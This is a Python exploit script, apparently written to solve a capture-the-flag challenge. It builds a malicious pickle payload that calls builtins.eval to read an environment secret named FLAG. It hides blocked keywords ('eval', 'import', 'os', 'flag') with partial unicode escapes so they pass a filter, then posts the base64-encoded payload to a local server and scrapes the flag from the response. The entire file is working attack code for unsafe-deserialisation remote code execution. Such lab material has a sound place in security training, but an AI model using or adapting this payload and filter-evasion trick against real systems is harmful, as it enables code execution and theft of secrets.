import base64
import re
import sys
from urllib.parse import urlencode
from urllib.request import Request, urlopen


DEFAULT_URL = "http://127.0.0.1:3001"


def unicode_pickle_string(value, hidden_words=()):
    hidden_positions = set()
    lowered = value.lower()
    for word in hidden_words:
        start = 0
        while True:
            start = lowered.find(word.lower(), start)
            if start == -1:
                break
            hidden_positions.add(start + len(word) // 2)
            start += len(word)

    escaped = "".join(
        f"\\u{ord(character):04x}" if index in hidden_positions else character
        for index, character in enumerate(value)
    )
    return b"V" + escaped.encode("ascii") + b"\n"


def build_payload():
    expression = "__import__('os').environ['FLAG']"
    return b"".join(
        (
            b"\x80\x04",  # protocol 4
            unicode_pickle_string("builtins", ("builtins",)),
            unicode_pickle_string("eval", ("eval",)),
            b"\x93",  # STACK_GLOBAL -> builtins.eval
            unicode_pickle_string(expression, ("import", "os", "flag")),
            b"\x85",  # TUPLE1
            b"R",  # REDUCE -> eval(expression)
            b".",  # STOP
        )
    )


def main():
    base_url = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_URL).rstrip("/")
    encoded_payload = base64.b64encode(build_payload()).decode("ascii")
    body = urlencode({"payload": encoded_payload}).encode("ascii")
    request = Request(
        f"{base_url}/",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    with urlopen(request, timeout=10) as response:
        page = response.read().decode("utf-8")
    match = re.search(r"InIt\{[^}]+\}", page)
    if not match:
        raise SystemExit("exploit ran, but no flag was found")

    print(f"Flag: {match.group(0)}")


if __name__ == "__main__":
    main()
